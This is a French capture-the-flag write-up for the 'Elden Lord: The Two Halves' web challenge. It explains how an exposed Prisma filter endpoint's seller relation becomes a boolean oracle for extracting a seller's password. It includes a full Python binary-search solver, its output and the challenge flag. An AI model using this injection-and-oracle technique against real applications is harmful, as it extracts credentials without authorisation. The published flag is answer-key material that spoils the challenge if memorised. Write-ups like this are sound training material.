# Elden Lord: The Two Halves — web (id 116, dynamic)

> The Golden Order sundered Marika and Radagon, and swore their secret could never be read.
> A patient merchant's ledger will whisper it back to thee, one letter at a time.

**Auteur :** al coach  
**Service :** https://web-elden-lord.challenges.bsides.shellmates.club

C'est la même application Elden Lord que *The Forge*, mais cette épreuve est indépendante et se concentre sur les marchands et la boutique. Le texte de l'énoncé est déjà une jolie description du mécanisme : un secret « divisé en deux » que l'on va faire parler un caractère à la fois via le registre d'un marchand.

## Un filtre Prisma exposé tel quel

Dans `/shop` et `/roundtable`, le front récupère les objets avec un appel de ce genre :

```js
$.ajax({
  url: "/api/filter",
  method: "POST",
  contentType: "application/json",
  data: JSON.stringify({ filter: { where: { ... } } })
});
```

Le serveur prend le `where` fourni et l'applique directement à une requête Prisma sur le modèle `Item`. Quand le filtre est invalide, le handler renvoie une erreur générique : « The merchant cannot make sense of that request. ». Les objets renvoyés portent un champ `sellerId`, et l'endpoint de détail `/api/item/ER-006` expose en plus une relation `seller` :

```json
{
  "id": "ER-006",
  "name": "Elden Lord's Greatsword",
  "description": "Forged from the Erdtree itself. Not for sale — but everything has a price, for those who know how to ask.",
  ...
  "sellerId": 6,
  "seller": { "username": "Radagon, the Elden Lord" }
}
```

Le vendeur d'ER-006 est donc **Radagon** (`sellerId = 6`), et sa description (« pour ceux qui savent demander ») invite clairement à interroger le filtre. Les autres marchands accessibles sont Kalé, Patches, Roderika, Varre et Twin Maiden Husks.

L'énumération des champs du modèle `Seller` avec l'oracle donne `id`, `username`, `email` et `password`. Pour Radagon, on connaît déjà `username = "Radagon, the Elden Lord"` et `email = "radagon@shellmates.ctf"` ; seul le `password` reste caché.

## Un oracle booléen via la relation seller

Puisque `where` est libre, on peut utiliser les filtres de relation de Prisma :

```json
{"filter": {"where": {"seller": {"is": {"password": {"startsWith": "5"}}}}}}
```

La réponse contient les objets dont le vendeur satisfait la condition : une liste non vide signifie que la condition est vraie, une liste vide qu'elle est fausse. Même si l'API ne renvoie jamais les champs `seller` dans les résultats du filtre (elle ne renvoie que les champs `Item`), on peut donc tester n'importe quelle condition sur les champs du vendeur. C'est un **oracle booléen** parfait.

## Jokers SQL et encadrement exact des préfixes

Attention cependant aux opérateurs textuels de Prisma : dans SQLite, `startsWith` et `contains` sont traduits en `LIKE`, où `%` et `_` sont des jokers. Tester `startsWith: "_"` renvoie vrai pour tous les vendeurs, puisque n'importe quel premier caractère correspond, et un préfixe contenant `_` peut matcher n'importe quoi. De plus, `LIKE` est insensible à la casse sur l'ASCII. Autant dire que `startsWith` est trompeur pour une extraction fiable.

On passe donc aux opérateurs de comparaison lexicographique `gte`/`lt`, avec un encadrement exact de préfixe :

- pour un préfixe `P`, les chaînes commençant par `P` sont exactement dans l'intervalle `[P, next_prefix(P))`, où `next_prefix(P)` incrémente le dernier caractère en gérant la retenue ;
- pour tester si le caractère suivant est supérieur ou égal à `c`, on filtre sur :

```json
{"seller": {"is": {"password": {"gte": "P" + c, "lt": next_prefix(P)}}}}
```

On fait alors une recherche binaire sur le code ASCII du caractère suivant. Pour savoir si l'on est arrivé à la fin de la chaîne, on teste `{"equals": P}`, et on vérifie qu'aucune chaîne plus longue ne commence par `P` avec `{"gte": P, "gt": P, "lt": next_prefix(P)}`.

## Extraction caractère par caractère

Le script `challenges/web/elden-lord-the-two-halves/solve.py` crée un compte joueur (nécessaire pour `/api/filter`), puis applique cette extraction sur `sellerId = 6` (Radagon). La sortie réelle, abrégée, ressemble à ceci :

```text
  '5'
  '5a'
  '5a7'
  ...
  '5a7390f597380ac8de3c62da69ec5623'
[+] secret extrait: 5a7390f597380ac8de3c62da69ec5623 (32 caractères)
[+] FLAG: shellmates{5a7390f597380ac8de3c62da69ec5623}
```

Le champ `password` de Radagon fait exactement 32 caractères hexadécimaux. La vérification est immédiate : les requêtes `equals` correspondantes renvoient l'objet ER-006, tandis que `gt` renvoie 0. À noter que les mots de passe des autres vendeurs accessibles (Kalé, Patches, Roderika, Varre, Twin Maiden Husks) font 16 caractères hexadécimaux, alors que celui de Radagon en fait 32 : c'est le secret spécial de l'épreuve, en deux moitiés de 16 caractères, d'où le titre *The Two Halves* et la référence à Marika et Radagon.

## Le script de résolution

```python
#!/usr/bin/env python3
"""Elden Lord: The Two Halves (id 116) — solveur.

Le filtre des marchands POST /api/filter applique le `where` Prisma fourni au
modèle Item. La relation `seller` permet de tester les champs du vendeur
(vendeur Radagon = sellerId 6) sans jamais les recevoir dans la réponse :
c'est un oracle booleen (la réponse est non vide si la condition matche).
On extrait le champ password de Radagon caractère par caractère par recherche
binaire (opérateurs gte/lt avec borne de préfixe), sans jamais utiliser
startsWith (LIKE), et on obtient le secret : 32 caractères hexadécimaux.
"""
import requests, urllib3, sys, time
urllib3.disable_warnings()

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://web-elden-lord.challenges.bsides.shellmates.club"

def main():
    s = requests.Session(); s.verify = False; s.headers.update({"Connection": "close"})
    def req(method, path, **kw):
        last = None
        for i in range(20):
            try:
                return s.request(method, BASE + path, timeout=15, **kw)
            except Exception as e:
                last = e; time.sleep(0.25 * (i + 1))
        raise last
    # Compte joueur requis pour /api/filter (inscription puis login auto).
    import secrets, json
    u = "tarn" + secrets.token_hex(3); pw = "Password123"; em = u + "@x.com"
    req("POST", "/register", data={"username": u, "email": em, "password": pw})
    print("[*] compte créé:", u)

    def oracle(cond):
        where = {"sellerId": 6, "seller": {"is": {"password": cond}}}
        r = req("POST", "/api/filter", json={"filter": {"where": where}})
        if r.status_code != 200:
            raise RuntimeError((r.status_code, r.text[:200]))
        return len(r.json()) > 0

    def next_prefix(p):
        arr = list(p)
        while arr:
            c = ord(arr[-1])
            if c < 0x10FFFF:
                arr[-1] = chr(c + 1); return "".join(arr)
            arr.pop()
        return None

    def ge(p, ch):
        cond = {"gte": p + ch}; up = next_prefix(p)
        if up: cond["lt"] = up
        return oracle(cond)

    p = ""
    print("[*] extraction du champ seller(6).password...")
    while len(p) < 64:
        if p and oracle({"equals": p}):
            break
        cond = {"gte": p, "gt": p}; up = next_prefix(p)
        if up: cond["lt"] = up
        if not oracle(cond): break
        # On sait que le secret est hexadécimal (on vérifie dynamiquement).
        lo, hi = 32, 126
        # recherche binaire sur les codes ASCII imprimables
        if not ge(p, chr(lo)):
            raise RuntimeError("caractère hors ASCII imprimable")
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if ge(p, chr(mid)): lo = mid
            else: hi = mid - 1
        p += chr(lo)
        print(f"  {p!r}", flush=True)
    print("[+] secret extrait:", p, f"({len(p)} caractères)")
    flag = "shellmates{" + p + "}"
    print("[+] FLAG:", flag)
    open("two_halves_flag.txt", "w").write(flag + "\n")

if __name__ == "__main__":
    main()
```

## Le flag

```text
shellmates{5a7390f597380ac8de3c62da69ec5623}
```
